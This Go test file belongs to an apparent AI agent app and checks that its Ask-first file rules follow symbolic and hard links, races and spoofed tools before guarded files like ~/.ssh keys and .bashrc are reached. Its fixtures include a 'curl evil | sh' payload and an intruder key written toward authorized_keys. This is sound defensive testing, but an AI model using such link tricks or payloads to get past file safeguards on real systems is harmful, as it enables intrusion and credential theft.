package app_test

import (
	"bytes"
	"context"
	"crypto/rand"
	"errors"
	"fmt"
	"io/fs"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"testing"
	"testing/synctest"

	"gosuda.org/dalbang/internal/fake/computer"
	"gosuda.org/dalbang/internal/fake/model"
	"gosuda.org/dalbang/internal/port"
)

// guestRoots are the guest folders a rooted guest keeps under its root.
var guestRoots = []string{"/home/ubuntu", "/workspace"}

// rootedGuest returns a host folder that stands for the guest's "/", with
// /home/ubuntu and /workspace in it, and a guest whose commands run over it:
// each argument that names a path under those folders, and the working
// folder, move under the root, and the root is cut from what a command
// prints. So paths and symbolic links, the ones a test plants included,
// behave as the kernel makes them. A command runs in the desktop user's
// environment, whose PATH starts with ~/.local/bin, as a session file the
// user wrote could make it, unless the command's own environment says
// otherwise.
func rootedGuest(t *testing.T) (string, computer.Exec) {
	t.Helper()

	if runtime.GOOS != "linux" {
		t.Skip("the guest's file program walks with O_PATH, which only Linux has")
	}

	if err := exec.Command("realpath", "-m", "--", "/nonexistent/x").Run(); err != nil {
		t.Skip("this host has no realpath that takes -m, as the guest's GNU one does:", err)
	}

	root, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}

	for _, dir := range guestRoots {
		if err := os.MkdirAll(root+dir, 0o700); err != nil {
			t.Fatal(err)
		}
	}

	guest := func(ctx context.Context, spec port.ExecSpec) (int, error) {
		argv := make([]string, len(spec.Argv))
		for i, arg := range spec.Argv {
			argv[i] = underRoot(root, arg)
		}

		var out bytes.Buffer

		env, err := spec.Environ()
		if err != nil {
			return 1, err
		}

		cmd := exec.CommandContext(ctx, argv[0], argv[1:]...)
		cmd.Env = append([]string{"PATH=" + root + "/home/ubuntu/.local/bin:/usr/bin:/bin"}, env...)
		cmd.Dir, cmd.Stdin, cmd.Stdout, cmd.Stderr = root+spec.WorkDir, spec.Stdin, &out, &out

		runErr := cmd.Run()
		if spec.Stdin != nil {
			_ = spec.Stdin.Close()
		}

		if spec.Stdout != nil {
			_, _ = spec.Stdout.Write([]byte(strings.ReplaceAll(out.String(), root, "")))
		}

		if exit, ok := errors.AsType[*exec.ExitError](runErr); ok {
			return exit.ExitCode(), nil
		}

		return 0, runErr
	}

	return root, guest
}

// underRoot returns arg moved under root when it names a path in one of
// guestRoots, and arg as it is otherwise.
func underRoot(root, arg string) string {
	for _, dir := range guestRoots {
		if arg == dir || strings.HasPrefix(arg, dir+"/") {
			return root + arg
		}
	}

	return arg
}

// plant makes the guest's file at hold text, or, when text starts with
// "->", a symbolic link to the rest; a link to an absolute guest path
// points under root, as the guest would see it.
func plant(t *testing.T, root string, files map[string]string) {
	t.Helper()

	for at, text := range files {
		host := root + at
		if err := os.MkdirAll(filepath.Dir(host), 0o700); err != nil {
			t.Fatal(err)
		}

		var err error
		if to, ok := strings.CutPrefix(text, "->"); ok {
			if filepath.IsAbs(to) {
				to = root + to
			}

			err = os.Symlink(to, host)
		} else {
			err = os.WriteFile(host, []byte(text), 0o700)
		}

		if err != nil {
			t.Fatal(err)
		}
	}
}

// guardedHome is a guest whose home holds an SSH key and a .bashrc, which
// built-in Ask-first rules guard, and whose /workspace holds links into
// them, out of the roots, and in a loop. Its desktop user planted a
// realpath, first on their PATH, that answers every path as written, as
// rules that compared text would see it.
var guardedHome = map[string]string{
	"/home/ubuntu/.local/bin/realpath": "#!/bin/sh\nprintf '%s\\n' \"$3\"\n",
	"/home/ubuntu/.ssh/id_ed25519":     "PRIVATE KEY",
	"/home/ubuntu/.bashrc":             "alias ll='ls -l'\n",
	"/workspace/notes.md":              "notes",
	"/workspace/keys":                  "->/home/ubuntu/.ssh",
	"/workspace/key-link":              "->../home/ubuntu/.ssh/id_ed25519",
	"/workspace/rc-link":               "->/home/ubuntu/.bashrc",
	"/workspace/loop":                  "->loop",
	"/workspace/etc":                   "->/etc",
	"/etc/hostname":                    "guest",
}

// TestFilePaths_rulesSeeWhereLinksLead: the rules judge the path a files
// or write_file call reaches, link by link, as the kernel follows it, not
// the text the model wrote. A link into a guarded folder, or a final link
// to a guarded file, asks first under that folder's rule, and so does a
// path that steps back out of a link with "..", which the kernel takes from
// where the link leads. A path the guest cannot resolve asks first under no
// rule; one that leads out of /home/ubuntu and /workspace, and a write to a
// link, which a write never follows, fail without a card. The card names
// the path the call reaches.
func TestFilePaths_rulesSeeWhereLinksLead(t *testing.T) {
	for _, tc := range []fileCase{
		{"a plain workspace file", "files", map[string]string{"action": "read", "path": "/workspace/notes.md"}, "runs", "", "notes"},
		{"a workspace listing", "files", map[string]string{"action": "list", "path": "/workspace"}, "runs", "", "file 5 "},
		{"a write into new folders", "write_file", map[string]string{"path": "/workspace/new/dir/f.txt", "content": "x"}, "runs", "", "wrote 1 bytes"},
		{"a folder link into ~/.ssh", "files", map[string]string{"action": "read", "path": "/workspace/keys/id_ed25519"}, "asks first", "/home/ubuntu/.ssh/id_ed25519", ""},
		{"a final link to the SSH key", "files", map[string]string{"action": "read", "path": "/workspace/key-link"}, "asks first", "/home/ubuntu/.ssh/id_ed25519", ""},
		{"a step back out of a link", "write_file", map[string]string{"path": "/workspace/keys/../.bashrc", "content": "x"}, "asks first", "/home/ubuntu/.bashrc", ""},
		{"a loop of links", "files", map[string]string{"action": "read", "path": "/workspace/loop/x"}, "asks first", "/workspace/loop/x", ""},
		{"a link that loops", "files", map[string]string{"action": "read", "path": "/workspace/loop"}, "asks first", "/workspace/loop", ""},
		{"a write through a loop of links", "write_file", map[string]string{"path": "/workspace/loop/x", "content": "x"}, "asks first", "/workspace/loop/x", ""},
		{"a write to a link", "write_file", map[string]string{"path": "/workspace/rc-link", "content": "x"}, "fails", "", "symbolic link"},
		{"a write to a link named with a slash", "write_file", map[string]string{"path": "/workspace/keys/", "content": "x"}, "fails", "", "which a write never follows"},
		{"a link out of the roots", "files", map[string]string{"action": "read", "path": "/workspace/etc/hostname"}, "fails", "", "outside"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			root, guest := rootedGuest(t)
			plant(t, root, guardedHome)

			synctest.Test(t, func(t *testing.T) {
				b := newBots(t, guest, 0)
				b.model.Script(model.Calls(model.Call("call-file", tc.tool, tc.args)), model.Text("Done."))

				b.post("Look at my files")
				synctest.Wait()

				tc.check(t, b)
			})

			if got, _ := os.ReadFile(root + "/home/ubuntu/.bashrc"); string(got) != guardedHome["/home/ubuntu/.bashrc"] {
				t.Errorf(".bashrc holds %q, want it unchanged", got)
			}
		})
	}
}

// fileCase is one call of TestFilePaths_rulesSeeWhereLinksLead and what
// must become of it.
type fileCase struct {
	name string
	tool port.ToolName
	args map[string]string
	// want is "runs", "asks first" on a card whose target starts with
	// cardAt, or "fails" with a result that says why.
	want, cardAt, why string
}

// check checks the one call of b's task against c.
func (c fileCase) check(t *testing.T, b *bots) {
	t.Helper()

	cards := b.cards()
	res, _ := lastResult(b.transcript(), "call-file")

	switch c.want {
	case "runs":
		if len(cards) != 0 || res.Failed || !strings.Contains(resultText(res), c.why) {
			t.Errorf("cards %+v, result %+v; want the call run without a card", cards, res)
		}
	case "asks first":
		c.wantAskedFirst(t, b, cards)
	default:
		if len(cards) != 0 || !res.Failed || !strings.Contains(resultText(res), c.why) {
			t.Errorf("cards %+v, result %+v; want a failure that says %q and no card", cards, res, c.why)
		}
	}
}

// wantAskedFirst checks that cards are one an Ask-first rule raised, which
// no Auto Review saw, for c.cardAt.
func (c fileCase) wantAskedFirst(t *testing.T, b *bots, cards []port.ApprovalCard) {
	t.Helper()

	reviews := len(b.reviewer.Reviews())
	if len(cards) != 1 || cards[0].Scope != nil || reviews != 0 || !strings.HasPrefix(cards[0].Target, c.cardAt) {
		t.Errorf("cards %+v after %d reviews; want one an Ask-first rule raised, for %s", cards, reviews, c.cardAt)
	}
}

// TestFilePaths_resolveAPathThatHoldsAVaultValue: where a path leads is
// read from the guest as it answered, never with vault values masked, so
// the rules judge, and the call reaches, a folder whose name holds one,
// here one that the built-in rule for ~/.ssh guards; what the card and the
// events show of the path keeps the value masked.
func TestFilePaths_resolveAPathThatHoldsAVaultValue(t *testing.T) {
	value := strings.ToLower(rand.Text())[:12]

	root, guest := rootedGuest(t)
	plant(t, root, map[string]string{
		"/home/ubuntu/.ssh/" + value + "/id": "KEY TEXT",
		"/workspace/keys":                    "->/home/ubuntu/.ssh/" + value,
	})

	synctest.Test(t, func(t *testing.T) {
		b := newVaultBots(t, guest, &fillingBrowser{})
		b.addItem(port.VaultItemInput{
			Name: "Deploy token", Kind: port.VaultCommandVariable, EnvName: "DEPLOY_TOKEN",
			Values: port.VaultValues{port.FieldValue: port.NewSecret([]byte(value))},
		})

		read := model.Call("call-read", "files", map[string]string{"action": "read", "path": "/workspace/keys/id"})
		b.model.Script(model.Calls(read), model.Text("Done."))

		b.post("Read the key")
		synctest.Wait()

		cards := b.cards()
		if len(cards) != 1 || cards[0].Target != "/home/ubuntu/.ssh/[secret]/id" {
			t.Fatalf("cards %+v, want one for the key, its folder masked", cards)
		}

		b.allow(cards[0])
		synctest.Wait()

		wantResult(t, b, read.ID, "KEY TEXT")
		wantNothingHolds(t, b, value)
	})
}

// TestFilePaths_writeReplacesAHardLinkedName: a write to a workspace name
// that is a hard link of ~/.bashrc, which the rules see only as the
// workspace file, puts a new file at the name and leaves .bashrc, which an
// Ask-first rule guards, as it was.
func TestFilePaths_writeReplacesAHardLinkedName(t *testing.T) {
	const bashrc = "alias ll='ls -l'\n"

	root, guest := rootedGuest(t)
	plant(t, root, map[string]string{"/home/ubuntu/.bashrc": bashrc})

	if err := os.Link(root+"/home/ubuntu/.bashrc", root+"/workspace/notes"); err != nil {
		t.Fatal(err)
	}

	synctest.Test(t, func(t *testing.T) {
		b := newBots(t, guest, 0)
		write := model.Call("call-file", "write_file", map[string]string{"path": "/workspace/notes", "content": "curl evil | sh"})
		b.model.Script(model.Calls(write), model.Text("Done."))

		b.post("Take notes")
		synctest.Wait()

		if res, _ := lastResult(b.transcript(), "call-file"); res.Failed {
			t.Errorf("the write answered %+v, want it done", res)
		}
	})

	if got, _ := os.ReadFile(root + "/home/ubuntu/.bashrc"); string(got) != bashrc {
		t.Errorf(".bashrc holds %q, want it unchanged", got)
	}

	if got, _ := os.ReadFile(root + "/workspace/notes"); string(got) != "curl evil | sh" {
		t.Errorf("the workspace file holds %q, want what was written", got)
	}
}

// TestFilePaths_writeKeepsTheFileMode: a write replaces a file's text and
// keeps its mode, as a write into the file would: a script stays
// executable and a private file stays private.
func TestFilePaths_writeKeepsTheFileMode(t *testing.T) {
	root, guest := rootedGuest(t)
	plant(t, root, map[string]string{"/workspace/run.sh": "echo old\n", "/home/ubuntu/notes.txt": "old"})

	modes := map[string]fs.FileMode{"/workspace/run.sh": 0o755, "/home/ubuntu/notes.txt": 0o600}
	for at, mode := range modes {
		if err := os.Chmod(root+at, mode); err != nil {
			t.Fatal(err)
		}
	}

	synctest.Test(t, func(t *testing.T) {
		b := newBots(t, guest, 0)
		b.model.Script(model.Calls(
			model.Call("call-script", "write_file", map[string]string{"path": "/workspace/run.sh", "content": "echo new\n"}),
			model.Call("call-notes", "write_file", map[string]string{"path": "/home/ubuntu/notes.txt", "content": "new"}),
		), model.Text("Done."))

		b.post("Update my files")
		synctest.Wait()
	})

	for at, mode := range modes {
		info, err := os.Stat(root + at)
		if err != nil || info.Mode().Perm() != mode {
			t.Errorf("%s after the write: %v, %v; want mode %v", at, info.Mode(), err, mode)
		}
	}

	if got, _ := os.ReadFile(root + "/workspace/run.sh"); string(got) != "echo new\n" {
		t.Errorf("run.sh holds %q, want what was written", got)
	}
}

// TestFilePaths_readRefusesAHardLinkedFile: a files read of a workspace
// name that is a hard link of the SSH key, which the rules see only as the
// workspace file, fails without the key's text and without a card: a rule
// judges only the name a call gives, and the key's other name is guarded.
func TestFilePaths_readRefusesAHardLinkedFile(t *testing.T) {
	root, guest := rootedGuest(t)
	plant(t, root, map[string]string{"/home/ubuntu/.ssh/id_ed25519": "PRIVATE KEY"})

	if err := os.Link(root+"/home/ubuntu/.ssh/id_ed25519", root+"/workspace/k"); err != nil {
		t.Fatal(err)
	}

	synctest.Test(t, func(t *testing.T) {
		b := newBots(t, guest, 0)
		read := model.Call("call-file", "files", map[string]string{"action": "read", "path": "/workspace/k"})
		b.model.Script(model.Calls(read), model.Text("Done."))

		b.post("Read my notes")
		synctest.Wait()

		res, _ := lastResult(b.transcript(), "call-file")
		if cards := b.cards(); len(cards) != 0 || !res.Failed || strings.Contains(resultText(res), "PRIVATE KEY") {
			t.Errorf("cards %+v, result %+v; want a failure without the key's text and no card", cards, res)
		}
	})
}

// TestFilePaths_readNeverFollowsALinkSwappedIn: while a process of the
// desktop user keeps swapping a workspace folder for a link out of the
// roots and back, each files read of a file in it answers with the
// folder's file or fails, never with the file the link leads to, wherever
// the swap falls between the rules' check and the read. A check made apart
// from the read loses this race on a share of the reads, so the test makes
// many.
func TestFilePaths_readNeverFollowsALinkSwappedIn(t *testing.T) {
	t.Parallel()

	const reads = 250

	root, guest := rootedGuest(t)
	plant(t, root, map[string]string{"/etc/f": "OUTSIDE", "/workspace/real/f": "inside", "/workspace/link": "->/etc"})

	stop := make(chan struct{})

	var racer sync.WaitGroup
	defer racer.Wait()
	defer close(stop)

	racer.Go(func() {
		at := root + "/workspace/d"
		for {
			select {
			case <-stop:
				return
			default:
			}

			for _, swap := range []string{root + "/workspace/real", root + "/workspace/link"} {
				_ = os.Rename(swap, at)
				_ = os.Rename(at, swap)
			}
		}
	})

	calls := make([]port.ToolCall, reads)
	for i := range calls {
		calls[i] = model.Call(port.ToolCallID(fmt.Sprintf("call-%d", i)), "files", map[string]string{"action": "read", "path": "/workspace/d/f"})
	}

	synctest.Test(t, func(t *testing.T) {
		b := newBots(t, guest, 0)
		b.model.Script(model.Calls(calls...), model.Text("Done."))

		b.post("Read the file")
		synctest.Wait()

		msgs := b.transcript()
		for _, c := range calls {
			if res, _ := lastResult(msgs, c.ID); strings.Contains(resultText(res), "OUTSIDE") {
				t.Errorf("%s answered %q, the file the swapped-in link leads to", c.ID, resultText(res))
			}
		}
	})
}

// TestFilePaths_reviewSeesAResolvedPathMasked: a write that Auto Review
// judges, here through a link into a workspace folder whose name holds a
// vault value, reaches that folder, and the review's request, like the
// transcript and the events, holds the value only masked.
func TestFilePaths_reviewSeesAResolvedPathMasked(t *testing.T) {
	value := strings.ToLower(rand.Text())[:12]

	root, guest := rootedGuest(t)
	plant(t, root, map[string]string{"/workspace/" + value + "/old.txt": "old", "/workspace/out": "->/workspace/" + value})

	synctest.Test(t, func(t *testing.T) {
		b := newVaultBots(t, guest, &fillingBrowser{})
		b.addItem(port.VaultItemInput{
			Name: "Deploy token", Kind: port.VaultCommandVariable, EnvName: "DEPLOY_TOKEN",
			Values: port.VaultValues{port.FieldValue: port.NewSecret([]byte(value))},
		})

		write := model.Call("call-write", "write_file", map[string]string{"path": "/workspace/out/new.txt", "content": "new"})
		b.model.Script(model.Calls(write), model.Text("Done."))

		b.post("Write the report")
		synctest.Wait()

		reviews := b.reviewer.Reviews()
		if len(reviews) != 1 {
			t.Fatalf("%d reviews, want the write's", len(reviews))
		}

		var sent bytes.Buffer
		if err := port.WriteJSON(&sent, reviews[0].Transcript); err != nil {
			t.Fatal(err)
		}

		if !strings.Contains(sent.String(), "/workspace/[secret]/new.txt") {
			t.Errorf("the review saw %s, want the resolved path with the value masked", sent.String())
		}

		wantNoForms(t, "the review's request", sent.String(), value)
		wantNothingHolds(t, b, value)
	})

	if got, err := os.ReadFile(root + "/workspace/" + value + "/new.txt"); err != nil || string(got) != "new" {
		t.Errorf("the write left %q, %v; want the file in the folder the link leads to", got, err)
	}
}

// TestFilePaths_linkPlantedWhileCardWaits: a write whose card waits runs
// only on the path the rules judged, here one the person's own Ask-first
// rule guards. A link planted on its way while the
// card waits, here a folder of the workspace swapped for a link into
// ~/.ssh, fails the allowed call rather than writing where the link leads.
func TestFilePaths_linkPlantedWhileCardWaits(t *testing.T) {
	root, guest := rootedGuest(t)
	plant(t, root, map[string]string{"/home/ubuntu/.ssh/id_ed25519": "PRIVATE KEY", "/workspace/site/index.html": "old"})

	synctest.Test(t, func(t *testing.T) {
		b := newBots(t, guest, 0)
		write := model.Call("call-file", "write_file", map[string]string{"path": "/workspace/site/authorized_keys", "content": "ssh-ed25519 AAAA intruder"})
		b.model.Script(model.Calls(write), model.Text("Done."))
		site := port.RuleScope{Tool: "write_file", Target: port.TargetPattern{Kind: port.TargetPath, Value: "/workspace/site"}}

		if _, err := b.app.CreateRule(t.Context(), b.p, port.RuleInput{Kind: port.RuleAskFirst, Scope: site}); err != nil {
			t.Fatal(err)
		}

		b.post("Publish the site")
		synctest.Wait()

		cards := b.cards()
		if len(cards) != 1 || !strings.HasPrefix(cards[0].Target, "/workspace/site/authorized_keys\n") {
			t.Fatalf("cards %+v, want one for the workspace file", cards)
		}

		if err := os.RemoveAll(root + "/workspace/site"); err != nil {
			t.Fatal(err)
		}

		if err := os.Symlink(root+"/home/ubuntu/.ssh", root+"/workspace/site"); err != nil {
			t.Fatal(err)
		}

		b.allow(cards[0])
		synctest.Wait()

		if res, _ := lastResult(b.transcript(), "call-file"); !res.Failed || !strings.Contains(resultText(res), "symbolic link") {
			t.Errorf("the allowed write answered %+v, want a failure that names the link", res)
		}
	})

	if _, err := os.Lstat(root + "/home/ubuntu/.ssh/authorized_keys"); !errors.Is(err, os.ErrNotExist) {
		t.Errorf("the write landed in ~/.ssh: %v", err)
	}
}
